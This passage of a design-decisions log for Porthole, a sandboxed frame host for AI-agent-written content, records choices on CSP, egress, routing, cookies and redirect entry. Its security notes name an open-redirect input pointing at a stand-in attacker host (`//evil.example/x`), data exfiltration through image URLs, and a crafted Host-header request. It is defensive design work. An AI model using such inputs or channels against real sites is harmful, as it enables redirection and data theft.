- core (`leak/served/outcome.spec.ts`): a failing locator gives `blocked: locate` and one host
  error, no content error; a throwing widget gives a content error only;
- React (`leak/react.spec.ts`): a throwing widget goes to `onContentError`, a display with an
  unserved capability to `onHostError` (`mount`), each with its source on `onError`.

Found on the way: on WebKit and Firefox a content error was reported without its message, because
their `error.stack` doesn't start with it the way V8's does, so the agent heard only a stack. The
shell now puts the message first there. Measured: WebKit mutes an opaque (`srcdoc`) frame's script
errors to "Script error.", so there the host gets a content error without its message; served
frames carry it on all three engines.
**Rejected.** Dropping host failures from `error` (it would break hosts that relied on seeing a
failed locate there).
**Revisit when** `error` can be removed (a major version).

## P056 · 2026-10-11 · `/server` routing a host can rely on · Accepted

**Decision.** Items 3, 4 and 8 of 0.1.4, and the second host's headers:
- **Reserved labels.** `content.reserved` takes whole labels, prefixes ending in `*` (`p-*`), or a
  function of the label. A function that throws reserves the label, so the request goes to the
  host's routes rather than being served as content. Requests in a reserved namespace return
  null, so a host routes its own `p-`/`w-` labels without wrapping `handle`. A host's naming may
  never produce a reserved label.
- **Host header.** The label is read from the request URL. If the Host header names another host
  and either of the two is under the content domain, the answer is a 400 page. A Host that is a
  local address (an IP literal, `localhost`, as Miniflare's `dispatchFetch` or a dev proxy sends)
  is not a name and isn't compared.
- **No upstream.** A server without an `upstream` serves only Porthole's own paths
  (`/__porthole/…`). Any other path gets a plain 404, not url mode's 401 "Open this from the
  app".
- **Indexing.** Every answer of Porthole's own says `x-robots-tag: noindex, nofollow`. Content
  origins are behind tickets.
- **Frame sources.** `embedderFrameSourcesOf(configs)` returns the embedding page's `frame-src`
  sources as a list, for a host that writes its own policy around them.

**Why.**
- One host shares its content domain with its own preview gateway on `p-…` labels. It had to
  route by label before `handle`.
- A Node adapter (Hono's `getRequestListener`) builds the URL from an absolute-form target
  (`GET http://other/…`) while the host, and any cache in front of it, routes by Host. A crafted
  request could get content served under another host's name.
- The second host rewrote every non-Porthole path to `/__porthole/not-found` to avoid the
  misleading 401, and sliced `embedderCsp`'s string to merge it.

**Tested.** Server tests cover:
- prefixes, a predicate, and a throwing predicate;
- names that would be reserved;
- a crafted Host, an absolute-form target, an agreeing Host with a default port, and a local
  address;
- the 404 without an upstream;
- the noindex header.

The Workers test (where Miniflare sends a local Host) still passes.
**Rejected.** Reading the label from the Host header instead: on Workers the URL is the routed
truth, and test runners send a local Host. Refusing every mismatch: it would refuse those runners.
**Revisit when** a host needs Porthole behind a proxy that rewrites Host (then
`X-Forwarded-Host`, by a decision).

## P057 · 2026-10-11 · Hosts lay out, identify and annotate displays as they write them · Accepted

**Decision.** Items 2, 6, 7, 9 and 10 of 0.1.4:
- **Shared storage, in the manual.** A config may say what the displays sharing an origin share
  (`storage: { shared: "conversation" }`, domain isolation only). The manual then says storage is
  shared across that scope and that keys need a prefix of the display's own.
- **Fill.** `MountOptions.fill` (React: `fill`) makes the frame fill its container, with the content
  scrolling inside, instead of growing with the content. Sizes are still reported.
- **Identity in React.** `config`, `instance`, `annotations` and the provider's `hostInfo` are
  compared by value. The provider's `locator` (like `confirm`) is read when used. An inline object
  no longer starts a running frame again.
- **Annotations settle.** Nothing is reported before the content is in place, nor while a run of
  changes settles. A `focus` asked for meanwhile waits, then scrolls and reports, so a focus right
  after `show` says where the mark is, never `orphaned` first. React's `focusedAnnotation` takes
  `{ id, key }` to focus the same mark again.
- **Served shells in the conformance suite.** `ServedConformanceHost.show` gets `options.content`
  for each shell, and a host that speaks to the shell sends it. A shell draws nothing, and reports
  no height, until it has content.

**Why.**
- One host scopes storage per conversation, so its widgets overwrote each other's keys untold.
- The second host needed `!important` CSS on Porthole's internal attributes to make an artifact
  fill its viewer.
- Hosts memoized config, instance, hostInfo and marks by hand, and one compared marks as JSON
  itself.
- Both hosts worked around a focus that said `orphaned` first.
- The first host's conformance host had to give shells content by itself.

**Tested.** On all three engines:
- React: inline objects across re-renders keep one display; an artifact fills its 300 px box and
  scrolls inside, and without `fill` grows to its cap.
- Annotations: a focus right after `show` gives two reports, both attached, the focused mark in
  view; marks shown before the content are reported once it arrives.
- The served shell cases pass against a `createHost` host whose frames take their content's height.
  Without content they time out clicking (checked by hand).

Unit tests cover the storage note and its validation.

**Rejected.**
- A dev-only warning for unstable props: comparing by value removes the need.
- `fill` in the config: it is the host's layout, per mount.

**Revisit when** a host's config or instance carries something that isn't plain data (then
compare it otherwise).

## P058 · 2026-10-11 · An opaque frame is as closed as its page; the suite says when a case can't be observed · Accepted

**Decision.** This is now documented in ARCHITECTURE (the network boundary) and DESIGN: a `srcdoc`
frame inherits the embedding page's whole policy along with its own. On a page with
`default-src 'none'` and a tight `connect-src` or `img-src`, opaque-mode content is more closed
than its config says. On such a page, hosts should prefer domain mode, whose frames inherit nothing.

The conformance suite detects this. When a positive control (`1.connect`'s allowed fetch,
`2.resources`'s allowed image) fails, the probe loads from the allowed origin once more and
watches for a CSP violation. A violation there can't come from the frame's own policy, which
allows that origin, so it is the page's. The probe then reports itself **inapplicable on this
host** (skipped, with the reason) instead of failing.

`12.no-confirm` does the same on a host that always has a confirm function (a default dialog), so
a display without one can't be shown. When it is asked anyway, it answers no and reports
inapplicable.

Probes get `context.inapplicable(reason)`. Item 3 of 0.1.5 (the second host's adoption).

**Why.** The second host's real page sends `default-src 'none'` and `connect-src 'self'`. Its
suite failed two positive controls that prove nothing about its isolation, and failed one case
that its React host can't set up.

**Tested.** `leak/inherited-policy.spec.ts` runs the three cases against a reference page closed
like the second host's (with its nonce, P054) and against a host that always confirms. Each
reports inapplicable with its reason. Against the plain reference host they still run and pass.

**Rejected.** Skipping the positive controls by host configuration (a host would turn them off
everywhere); parsing the page's policy from its headers (frames see what applies, headers don't
show meta policies).
**Revisit when** a browser lets an embedding page give a `srcdoc` frame a policy of its own.

## P059 · 2026-10-11 · Passive content may load from any https site, by the host's explicit choice · Accepted

**Decision.** `egress.anyHttps` lists the passive kinds that may load from any https site:
`img`, `media` and `font`. Those CSP directives get `https:`. Scripts, styles, data (`connect`),
workers and frames never get it, and a config naming any other kind is refused. The manual and
the tool description say "images … from any https site". Nothing is opened by default. The MCP
sandbox proxy keeps the host config's choice; a view can't ask for it. Item 2 of 0.1.5.

**Risk it re-opens.**
- Any site the content names learns that someone viewed it, and from which address.
- The content can send data out in an image URL to a server of its choosing. Egress closes this
  channel by default (P006); this flag reopens it for these kinds.
- An attacker who controls an image can show anything in the frame. The frame is still the
  content's own; nothing reaches the host.

**Why.** A host showing existing reports needs their hotlinked images to work.

**Tested** (`leak/cdn.spec.ts`, all three engines): with `anyHttps: ["img", "media"]`, a hotlinked
image from a routed stranger's site loads. A script, a stylesheet and a fetch to the same site
never reach it. Without the flag, the image doesn't either. The agreement test checks that only
passive directives carry `https:` and that the manual says "from any https site" exactly when the
CSP does.

**Rejected.**
- `*` or `http:` (cleartext, and loopback/LAN reach).
- Allowing it for styles: CSS can probe and leak through selectors.
- Per-site lists: the host doesn't know the hotlinked sites.

**Revisit when** a host needs it for a kind that runs code: never by this flag.

## P060 · 2026-10-11 · A wildcard over a public suffix is refused · Accepted

**Decision.** An origin source `scheme://*.<base>` is refused when `<base>` is a single label
(`*.com`, `*.dev`; except `localhost`, for loopback development). It is also refused when
`<base>` is on a built-in list of common public suffixes:
- registries' second levels (`co.uk`, `com.au`, `co.jp`, …);
- hosting platforms where anyone gets a name (`github.io`, `pages.dev`, `workers.dev`,
  `vercel.app`, `netlify.app`, `amazonaws.com`, `cloudfront.net`, …).

The refusal says why and what to write instead. A wildcard over a domain under such a suffix
(`*.example.co.uk`, `*.me.github.io`) is fine. This applies to egress, content origins, and an
MCP view's declared domains (dropped there). Item 1 of 0.1.5 (a bug: `https://*.com` was
accepted).

**Why.** A wildcard over a public suffix opens every stranger's site, which is what egress control
exists to prevent.

**Tested** in unit tests: the refusals, the reason, wildcards accepted under such suffixes, and a
preset refusing a content origin.

**Rejected.** Shipping the whole Public Suffix List (about 200 KB, and a moving target). A wildcard
should name the host's own domain; the list covers the common ways it wouldn't.
**Revisit when** a host hits a suffix the list lacks (add it).

## P061 · 2026-10-11 · A theme event means the theme changed · Accepted

**Decision.** The shell fires the config's theme event only when the scheme or an applied value
changed since the content was last told:
- never for the theme a display starts with, at mount;
- never for a host context that repeats what the content has.

The React binding no longer calls `setTheme` or `refreshTheme` on mount: it does so only when
`scheme` or `themeKey` differ from what the display was made with. Item 4 of 0.1.5
(botiverse/porthole#3).

**Why.** Under the React binding, every mount called `setTheme` with the scheme the display
already had, two animation frames later. When the handshake and the content's scripts finished
within those frames, the content heard a "flip" to its own scheme. `[11.theme-flip]` failed about
1 run in 5 on the first host's React conformance host.

**Tested:**
- `11.theme-flip` now asserts no event at mount and none for a `setTheme` to the same scheme,
  before it flips (all three engines, repeated).
- A React test mounts a display listening for theme events, re-renders it unchanged, then flips
  it: exactly one event.

**Revisit when** content needs an event for values that change while the scheme doesn't (it gets
one now; the rule is "changed", not "flipped").

## P062 · 2026-10-11 · `served.domain.egress` holds a host to its own config's egress · Accepted

**Decision.** The served egress case no longer assumes images are closed. It tries a fetch, an
image, an audio element, a script, a stylesheet and a nested frame toward the host's canaries. It
reads the policy that applied to the document from the violations those attempts raise.
- **Always.** Scripts, styles, fetches and frames never reach the canary, and none of their
  directives (nor `default-src`) opens a scheme.
- **Images and media** must stay closed, unless the config opened them to any https site
  (`anyHttps`, P059). Then, with an https canary, the image must reach it. The case reports this
  as expected (an annotation naming P059), not as a failure, the way P058 reports a page's own
  policy. Media is measured, not asserted (engines differ on preloading).

Follow-up to 0.1.5 (the second host's adoption).
**Why.** A host that opts into `anyHttps` had to skip the built-in case and write its own
(`served.domain.egress-any-https`). Its logic is folded in here, so the host can drop it.
**Tested.**
- The case passes against the reference serving and a `createHost` host, both closed.
- It passes against a host whose shells open images and media (`leak/served/any-https.spec.ts`,
  with its canaries on a routed https site). The image and the audio reached the site; the fetch,
  script, stylesheet and frame didn't.

## P064 · 2026-10-11 · The manual states every sandbox limit content can trip over, and each claim has a browser check · Accepted

**Decision.** The `widget` topic's "The sandbox:" list replaces the old "Not allowed" line. Each
line comes from `manualLimits(config)`, which derives every limit from the config: the sandbox
tokens, declared capabilities and globals, egress, and isolation. Every limit has an id, and
`LIMIT_CHECKS` names the browser checks that prove it. These are new item-14 probes (`14.<id>`)
and served cases (`served.domain.address`, `served.domain.storage-scope`).

`test/limits.test.ts` fails in three cases:
- a limit names no check;
- a limit names a check no suite defines;
- the list holds a line that isn't a limit.

So a new line can't go untested.

The limits:
- **Failure:** what's blocked fails silently (worded by `errors` since 0.1.8: P067).
- **Loading:** the network; assets inline.
- **Shell-less behavior:** dialogs (confirm false, prompt null); print; downloads; forms;
  mailto:/tel:/sms: links; windows.
- **Platform:** devices denied without asking (file inputs work); blob: workers (no service
  workers, no WebRTC); sound only from a click.
- **Context:** the frame's address; the shell's own removals.
- **Storage** (in the interactive topic): it can throw in domain mode.

Item 1 of 0.1.7 (the owner's benchmark against another artifact host's page contract).

**Why.** The manual named only some limits ("Not allowed: …"), and several silently change
behavior. The advice to handle forms on submit would have failed: Chromium and Firefox fire no
submit event in a sandbox without `allow-forms`.

**Measured** on Chromium, WebKit and Firefox, in opaque frames and on the served origin. Each
difference is stated as the behavior safe on all three:
- submit events fire on WebKit only;
- `window.open` returns null on two engines and throws on Firefox;
- an opaque frame's `navigator.serviceWorker` throws on reading on Chromium and WebKit, and
  `register` rejects on Firefox;
- `play()` without a click is refused on Chromium and WebKit and allowed by Playwright's Firefox;
- getUserMedia rejects with `NotFoundError` on headless Chromium and `NotAllowedError` elsewhere;
- Web Share is absent on all three.

**Limits.** "Reads and writes can throw" (domain storage) and "sound only from a click" are
browser policy that the suite can't force everywhere. Their checks prove the half that is
observable (storage persists per scope; `play()` in a click plays). On a page whose own policy
closes blob: workers, `14.workers` reports itself inapplicable (P058).
**Rejected.** A hand-written list of limits (it drifts from the config); stating per-engine
behavior (the manual is read once, for every engine).
**Revisit when** a sandbox token or capability changes what content can do: add its limit and a
check, or the unit test fails.

## P065 · 2026-10-11 · A config says a whole-page viewer's shape, and the manual and behavior follow · Accepted

**Decision.** The first artifact-page host's served config made the manual say false things. New
config fields express its shape, and each drives the manual and the behavior it implies:
- **`layout.kind: "fill"`** (default `"flow"`):
  - Behavior: every mount fills its container (`MountOptions.fill`, React `fill`), and the
    content scrolls itself.
  - Manual: "about N px wide on a phone and as wide as the window on a desktop"; "as tall as the
    window: the page scrolls itself, and position: fixed and sticky work"; read the window's
    width. The card's height cap and the "No position: fixed" line go. The tool description
    says it fills the viewer.
- **`theme.documents: "never"`** (pages only; refused for fragments, which take the theme they
  are drawn in):
  - Behavior: the frame always gets the light values and a light `color-scheme`, and the shell
    never themes the page even if it declares light and dark. `setTheme` doesn't reach it, so it
    hears no theme event.
  - Manual: it always shows in light; style it yourself; `prefers-color-scheme` may report the
    reader's system setting, so don't rely on it. The theme-change and redraw sentences go.
- **`limits.maxBytes`** is stated in KB, or MB from a megabyte up ("Keep it under 10 MB.").
- **`storage.scope`** (domain only, exclusive with `storage.shared`) names what one display's
  storage is kept for ("this artifact, across its versions"). It adds no prefix advice, since
  only one display uses the origin at a time.
- **`errors: "agent" | "host" | "none"`** says where the content's errors go:
  - `agent`: "comes back to you, so you can fix it";
  - `host`: "goes to the app, not to you: test what you write";
  - `none`: no `reportError` (the preset drops it; validation keeps the two consistent), and
    "nothing reports what your code throws".

  Absent, the old "reported to the app" stays.

Item 2 of 0.1.7.

**Measured** with the person on dark: inside a page's frame whose element says light,
`prefers-color-scheme` reports light on WebKit and Firefox and dark on Chromium. Hence the
manual's "may report the reader's system setting".

**Tested.**
- Browser checks (all three engines, in `LIMIT_CHECKS` under `layout`, `theme` and `errors`):
  - `14.fill`: the frame keeps its box's 400 px, the page scrolls, a fixed bar stays at the top;
  - `14.theme-never`: light values, no `data-theme`, a light frame element, no theme event after
    a flip to dark;
  - `14.errors`: a throw reaches the host with `reportError`, and nothing reaches it with
    `errors: "none"`.
- Unit tests: the manual and tool description for the viewer's config, every field's
  validation, and an agreement case.

**Rejected.**
- Host-side patches to the manual's text: the config is the source.
- Making `"never"` the default for pages: hosts that theme pages would lose it.
**Revisit when** a host needs a theme of its own that isn't light (then a fixed scheme value).

## P066 · 2026-10-12 · The host kit: an app writes its policy, Porthole the machinery around `/server` · Accepted

**Decision.** Porthole 0.2.0 takes in the host-side machinery both hosts wrote around `/server`
(DESIGN § "The host kit"):
- `createContentHost`: the routing middleware (fetch/Workers; reserved labels handed back), the
  issue endpoint, `meta`, `frameSources`, the domain helpers and their guards, and an optional
  health gate with an opaque fallback;
- `@botiverse/porthole/node`: the Node adapter, WebSocket upgrades included, and the health
  probe;
- the client's `httpLocator` and `servedOrOpaque`;
- a framework-free conformance runner an app points at its real page (`defineHostConformance`);
- a prod-shaped docker profile (`ops/prod-shape`) and CI on every push.

The app keeps four callbacks (`instance`, `access`, `authorize`, `source`), plus `entry.at` with
redirect entry (P068), and its settings. Answers to the questions left open by the proposal:
1. **Clashes.** Porthole never serves a content domain that holds an app origin or may share
   its site. With the health gate (the opaque fallback) on, such settings are a lasting
   "unhealthy: misconfigured, <reason>": logged once with a stable event name
   (`porthole.content.misconfigured`, its `code`), `meta().served` false, frames opaque.
   Without it, `contentDomain`/`createContentHost` throw a `ContentDomainError` at startup.
   Fail closed either way; no separate switch.
2. **The issue body** is always `{ instance }`, the `InstanceRef` wire shape. The app's
   `instance` callback treats it as a proposal: it validates and normalizes it, derives the scope
   from what it names, and refuses anything else. App ids travel in the document's fields. The
   client never chooses an origin.
3. **The conformance harness has no React.** It is framework-free, on the core's `createHost`,
   loaded on the app's page as a script from the page's own origin under its nonce. An app's own
   frame components are covered by its own e2e; Porthole's React binding by Porthole's tests.

The Workers path uses no Node API (tested under workerd with D1); the health probe is optional
there.
**Why.**
- The first host wrote 1,738 lines (domain, displays, health, the content router, the client's
  served frames, its conformance host); the second 2,305 (content service, content mapping, the
  frame API, the client frame, its conformance tools). Most of it is the same code.
- Their copies already disagreed: the scheme from a public URL or from `*.localhost`; a clash
  logged and disabled, or failed closed. Neither was tested over TLS or on same-site siblings.

**Measured** in the prod shape (https, Caddy's internal CA, `*.content.test` siblings):
- the whole leak suite and the served cases pass on Chromium, WebKit and Firefox, as on
  loopback;
- a `Domain=content.test` cookie set by a sibling label reaches every content origin (same site
  without a Public Suffix List entry, P047); `__Host-` cookies can't be set that way, and nothing
  a sibling plants opens content;
- Playwright's Firefox reads neither the system's trust store nor an enterprise policy, so its
  prod-shape project overrides certificate errors (pages stay https, secure contexts); Chromium
  and WebKit check the chain.

**Rejected.** A separate switch for clash handling (two ways to fail, one of them open); the
app's own body fields on the wire (each app's client would choose what the server trusts);
bundling React in the harness (it would test Porthole's binding on the app's page, not the app).
**Revisit when** a third host needs something the four callbacks can't say.

## P067 · 2026-10-12 · The manual's silent line says where a block is reported, by `errors` · Accepted

**Decision.** The `silent` limit (P064) follows the config's `errors` (P065), as the Errors line
does:
- no `reportError` (`errors: "none"`, or none declared): "fails silently … and nothing shows an
  error", as before;
- `agent`: a block shows nothing on the page, and comes back to the agent as an error, so it
  checks them;
- `host`: the app is told of each block, the agent isn't;
- unset with `reportError` declared: each block is reported to the app.

`14.silent` now checks both halves: nothing is shown and nothing leaves, and the host hears of a
block where `reportError` is declared and nothing where it isn't (`errors: "none"`). Issue #4,
0.1.8.
**Why.** The shell reports every CSP violation through `reportError` ("Blocked by the sandbox:
…"). For a host with `errors: "agent"` (Ferry), "nothing shows an error" was false, and it
contradicted the manual's own Errors line. The check asserted only that no dialog opened, so it
passed while the line claimed more than it proved.
**Rejected.** Ending the line at "a blocked fetch rejects": the agent then isn't told that blocks
come back to it, which is what makes it check them.
**Revisit when** the shell reports blocks other than through `reportError`.

## P068 · 2026-10-12 · Redirect entry: every instance has a clean address that opens directly · Accepted

**Decision.** With `entry` set, every instance has a clean, stable address (`urlOf(scope,
path)`, `https://a-<id>.content.example.com/v/3`) that works when opened directly: a new tab, a
reload, a bookmark, a link sent to someone with access.
- A request on a clean address without a cookie for it is sent (302) to the app's authorize
  route (`ContentHost.authorize`, on an app origin) with a signed state: the label, the path, a
  nonce, five minutes. The content origin sets a cookie holding the nonce, in the session
  cookie's context (partitioned in a frame, `Lax` on a tab).
- The route asks the app: `entry.at(scope, path)` (the path names the instance; the query never
  does) and `access`. Not signed in: on a tab, the app's own sign-in (`signIn(returnTo)`), which
  comes back to the route; in a frame, never the sign-in, a plain page asking for a new tab
  (`blocked: sign-in`). No access: the app's refusal page on a tab (`entry.refusal`), a plain
  page in a frame; never content.
- Granted: a 302 to `/__porthole/entry?code=…` on the instance's own origin. The code is a
  one-time ticket (60 s) bound to the label, the path and the nonce. It is redeemed once, only on
  its label, only with the nonce's cookie; the session it buys is bound to the path; a 303 goes
  to the clean address.
- A browser that keeps no cookie in a frame (WebKit, P025) arrives at the redeem without the
  nonce: the "open in a new tab" outcome (`blocked: cookies`). A path whose session still didn't
  come back after a redeem is caught on the next bounce (the nonce cookie marks it entered for
  60 s): the same outcome, no loop.
- The redirect pages on the app origin are Porthole's (no app chrome), framable only by the app
  origins, their one script inline under its hash; the frame transport hears frame status, and
  nothing else, from the host's own origin.
- Tickets stay: frames should use them (no extra round trip; no dependence on the app's cookie
  inside a frame). Clean addresses are for tabs, links, bookmarks and reloads: a host's "open in a
  new tab" and "copy link" use `urlOf`. Redirect entry needs a naming that says a label's scope
  (`prefixedName` does; keyed labels are one-way).

**Security.**
- *Open redirects.* The authorize route redirects only to `/__porthole/entry` on the label in a
  state it verified; the redeem redirects only to its own origin plus the path from that state,
  as an absolute URL (`//evil.example/x` stays a path on the instance's origin). The app's
  `signIn` gets the authorize URL as `returnTo` and must come back only to its own paths.
- *CSRF and state binding.* The state is signed (HMAC under the server's key, typed apart from
  session cookies) and expires in five minutes. The code is bound to the state's nonce, whose
  cookie lives only in the browser that began: a code sent to someone else's browser (login
  CSRF, session fixation) opens nothing. A code is bound to its label: taken to another
  instance's origin, it is refused and spent.
- *The code.* It lives in an address for one hop (a redirect, so never in history), every
  redirect answer sends `Referrer-Policy: no-referrer` and `Cache-Control: no-store`, and
  Porthole never logs it (an edge's access log may: keep codes out of logs there, or log paths
  without queries).
- *The new opening.* A request without a cookie used to be refused; it is now handed to the
  app, whose session decides. The app's sign-in and refusal never render in a frame. The host's
  own origin may now report a frame's status (only that: a protocol message from there is
  dropped, `test/transport.test.ts`).

**Measured** (the `served.entry.*` cases, on loopback and in the prod shape): a clean address
opens directly signed in, signed out through the app's sign-in, and gives the app's refusal
without access, on all three engines; a replayed code and a code taken to another instance's
origin open nothing. In a frame, the app's `SameSite=Lax` cookie reaches its authorize route
after the cross-site redirect from the content origin on Chromium (the frame shows the content),
and not on Firefox or WebKit (the frame asks for a tab to sign in). That is why frames should use
tickets.

**Rejected.**
- A `?ticket=` address for tabs and links: not stable, not shareable, and spent once.
- An entry page that checks the cookie with a script: the nonce cookie at the redeem tells the
  same thing on the server, before anything renders, with no script on either origin.
- Binding the session to the query too: two queries on one path would take two cookies for one
  document.

**Revisit when** a host needs clean addresses for keyed labels (a lookup from label to scope),
or a browser starts sending `Lax` cookies on framed redirects everywhere (then frames could use
clean addresses too).

## P069 · 2026-10-12 · The manual says what the page host means: call the guide tool, fill the viewer, no theme lines when unthemed; 14.sound reports an inherited block · Accepted

**Decision.** From the first artifact-page host reading its generated manual (0.2.1):
- With `guide.guideToolName`, the tool description says to *call* the guide tool ("Call
  read_page_guide once before your first page"): it is a tool, not a document.
- With `layout.kind: "fill"`, the frame fills the app's viewer, which is often smaller than the
  window (toolbars, side panels): the manual says "fills the app's viewer", "as tall as the
  viewer, not the window", and to read the frame's own width; it keeps "design for the phone's
  width first". This supersedes P065's "as tall as the window" wording.
- With `theme.documents: "never"`, the manual has no theme line but "always light: style it
  yourself" and the `prefers-color-scheme` caveat: the example's "cards that read in both
  themes" and "the app's light palette" go.
- `14.sound` detects that the page's own CSP (which an opaque frame inherits) blocks its `data:`
  media (`media-src`) and reports itself inapplicable, as `1.connect`, `2.resources`,
  `12.no-confirm` and `14.workers` do (P058); `leak/inherited-policy.spec.ts` proves it on a
  closed page on all three engines.

**Why.** Each line was false or misleading for that host (a document to read, the window's size,
both themes), and the host skipped `14.sound` by hand on a page whose `media-src 'self'` the
frame inherits.
**Revisit when** a host's viewer is the whole window (the wording is still true there).

## P070 · 2026-10-12 · The host kit, from its first two adopters: unknown addresses 404, pages that talk past a desktop scheme, streams that stop · Accepted

**Decision.** 0.2.2 fixes what Ferry and Raft Artifacts hit adopting the kit (#5, #6), so neither
needs a workaround. Additions only; the API is otherwise the same.
1. **An address that names nothing is a 404 on the content domain.** A label the naming never
   makes (`www`, `f`, garbage), the bare domain, and a clean address whose `entry.at` (asked on
   the content origin with no viewer) gives null or undefined get Porthole's 404 there. Only an
   instance that exists and lacks a cookie goes to the app's authorize route. `/server` takes it
   as `entry.named(label, path)`; a naming's `scopeOf` already refuses labels it never makes.
2. **`reserved` is for labels the app itself serves** on the content domain (Ferry's `p-*`
   previews); a label nothing serves needs no entry (item 1).
3. **The entry hooks get the address decoded** (`EntryContext`: label, scope, path, clean URL,
   instance, framed), and `refusal` may return nothing to use Porthole's page.
4. **`/server` exports the types an app's callbacks use**: `InstanceRef`, `FrameLocation`,
   `ServedDocument`, `PortholeConfig`, `EntryContext`.
5. **The runner:** `instances` and the entry addresses may be async (a page published on demand,
   its real instance then asked of the issue endpoint); `entry.unknown` adds
   `served.entry.unknown`; tests are located at the app's `defineHostConformance` call (compiled
   there with `vm`'s file name and line), so `playwright test <spec>` selects them.
6. **The pages' frame status survives a desktop scheme among the host origins (#5).** Each web
   host origin is told in its own `try`; where the host origins hold another scheme
   (`ferry://app`, which no browser takes as a target origin) and the parent isn't known to be a
   web host origin (`location.ancestorOrigins`), the word goes to the parent as `*`. Before, one
   throwing `postMessage` stopped the entry page before its cookie check, so every framed
   url-mode app stayed on "Opening the app…".
7. **`nodeHost` streams (#6):** the request carries a signal aborted when the client leaves
   (`proxyTo` passes it to the relay); the body is written as the socket drains and cancelled
   when the client leaves; an error mid-body destroys the response.
8. **`health.onChange(view)`** is told each change of the gate's state.
9. **The npm package carries the docs** (`docs/DESIGN.md`, `DECISIONS.md` and the rest).

**Risks.**
- Item 1 tells anyone whether an address names something (404, or a trip to the app). Labels
  under `prefixedName` were guessable already; an app that must not say so can answer `at` for
  every well-formed address and let `access` refuse.
- Item 6 sends the frame status to `*` in one case. The pages that send it are framable only by
  the host origins (`frame-ancestors`), so their parent is one, and what they say (entering,
  blocked and why) is no secret. Bounded by `test/pages.test.ts` and the kit's
  `served.url.framed`, which runs with a desktop scheme among the host origins on every engine.

**Why.** Before 0.2.0 these labels were 404s on the content domain, and production said so. The
other items are each a workaround an adopter wrote: the content-origin state re-parsed in its
hooks, labels left out of `reserved` (which looked like the way to keep them unanswered), http
origins only so the entry page wouldn't hang, its own streaming relay before `nodeHost`, its
own served flag in the `log` callback, a `-g` filter to find its tests.
**Revisit when** an app needs an address that exists but must not be told apart from one that
doesn't (then `at` grows a way to say "ask the app").

## P071 · 2026-10-12 · Adopting from the package alone: a README, examples, ADOPTING.md, and fixes a cold adopter hit · Accepted

**Decision.** A fresh agent adopted 0.2.2 from the npm package alone (Node and Workers, about 25
minutes, 130 lines); everything it hit was documentation, or small. 0.2.3:
- **Docs in the package:** a README with a quickstart; `docs/ADOPTING.md`, the adopter's path
  apart from DESIGN (the server, the page, its CSP, Workers, local development, the agent's
  tools, conformance, expected noise); DESIGN's snippet fixed (`Response.redirect` needs an
  absolute URL outside a browser; `configs` keyed `artifact`, the preset an artifact names by
  default; one secret name, `PORTHOLE_SECRET`).
- **Runnable examples in the package:** `examples/app.mjs` (one app, runtime-agnostic, with a
  conformance test mode), `examples/node/`, `examples/workers/` (D1 migration, `wrangler.jsonc`
  with `run_worker_first`), `examples/conformance/` (the suite against it, three engines). The
  page reports a client module that fails to load; the sign-in page has no `form-action`, which
  would hold the redirect back to the content origin.
- **`npx porthole`:** `secret` makes a `PORTHOLE_SECRET`; `d1-schema` prints the migration.
- **One way to fill:** the config's `layout.kind: "fill"`, which the manual follows.
  `MountOptions.fill` and `<PortholeFrame fill>` are deprecated (they size the frame only).
- **`'unsafe-eval'` in content's CSP is kept, and said:** content is the agent's own script
  (`'unsafe-inline'`), so eval adds no capability; libraries content uses (Vue's in-browser
  build, Alpine.js, Vega) and WebAssembly need it. Isolation comes from the origin, the sandbox and
  egress.
- **Conformance for an app that serves only stored pages:** `instances.shell` is optional (the
  domain cases run on `artifact(scope, "1")`); `conformancePage(version)` is the exact test page
  (also from `/server`, free of Playwright); `entry.denied`, `atSignIn` and `completeSignIn` are
  optional; `entry.unknown: "derive"`; `conformanceProjects(devices)`; `onDemand`;
  `defineHostConformance` takes any `TestType` without a cast. Test mode is documented with its
  warning: never ship it.
- **`14.inline-assets`** reports itself inapplicable where the page's own CSP (which an opaque
  frame inherits) blocks data: images or inline styles, as its siblings do (P058).
- **Host errors never quote a located URL** (it carries a ticket): they name its origin.

**Why.** The cold adopter's top ten were all here: no README, the runnable example unshipped,
adopter docs buried in DESIGN, no client snippet, a conformance runner that demanded what an
artifact-only app lacks, two snippet bugs, no word on the page's CSP, two ways to fill (one of
which left the manual wrong), Workers specifics, and local development.
**Revisit when** a second cold adoption (after 0.3) finds friction these don't cover.

## P072 · 2026-10-12 · Host kit 0.3: the client, the bootstrap and the relay, so adopters stop writing glue · Accepted

**Decision.** After 0.2.2 the server's content file is policy and little
else; the glue moved to the client, the bootstrap and url mode. Ferry still writes about 1,650
lines of glue and workarounds, Raft about 450 (notes/porthole-0.3-audit.md). 0.3 adds, all
additive:

1. **`defineDisplays(kinds)`** (core): one registry for every kind an app shows.

   ```ts
   const displays = defineDisplays({
     widget: { preset: "inlineWidget", options: { capabilities: { sendPrompt: {} } } },
     page:   { preset: "artifact", options: { layout: { kind: "fill" } } },
     preview:{ preset: "url", options: {} },               // url mode: served only
   });
   displays.opaque("widget");                              // PortholeConfig
   displays.served(contentSource);                         // Record<kind, PortholeConfig> | null, memoized
   displays.configFor(instance, contentSource | null);     // by the document's kind and preset
   displays.frameSources(contentSource, { authorizeUrl }); // for a CSP built without a ContentHost (Vite, Electron)
   displays.guideConfig("widget", "served" | "opaque");    // the agent's manual, without real origins
   ```

   `createContentHost({ displays })` and `defineHostConformance({ displays })` take it in place of
   `configs` and `config(instance)` (both stay).
2. **Conventional routes and bootstrap** (/server, /node):
   - `content.routes(viewerOf, { prefix = "/porthole" })`: `POST frames` (issue), `GET authorize`,
     `GET meta`, `POST handoff` (item 6), one mount. `entry.authorizeUrl` defaults to
     `${appOrigins[0]}${prefix}/authorize`.
   - `GET meta` answers `ContentClientMeta`: `{ served, contentSource, frameSources, health }`.
   - `issue` answers 201 `{ url, origin, link? }`: `link` is the clean address, where
     `entry.pathOf(instance)` names the instance's path.
   - `contentHostFor((env) => options)` on Workers: one host per `env`, a fail-closed 503 naming
     the problem (logged once), `fetch(request, env)` answering the content domain first.
   - `nodeServer({ content, app, upgrade?, appSocket? })`: the `http.Server`, the gate started on
     listen and stopped on close.
3. **The client served kit** (core, React):
   - `portholeClient({ base = "/porthole", headers?, credentials?, displays })`: `meta()`,
     `subscribe()`, `config(kind)` (served or opaque, null until meta is known), the locator,
     `link(instance)`, `openInTab(instance)` (a blank tab inside the click, then the link).
   - React: `<PortholeProvider client>` and `<PortholeView display="page" instance={…}
     content={…} fallback={({ kind, message, link, retry }) => …} />`, where `kind` is
     `needs-tab | denied | expired | failed | timeout`, worded as Porthole's pages word them.
     `usePortholeLink(instance)` gives `{ link, open, copy }`.
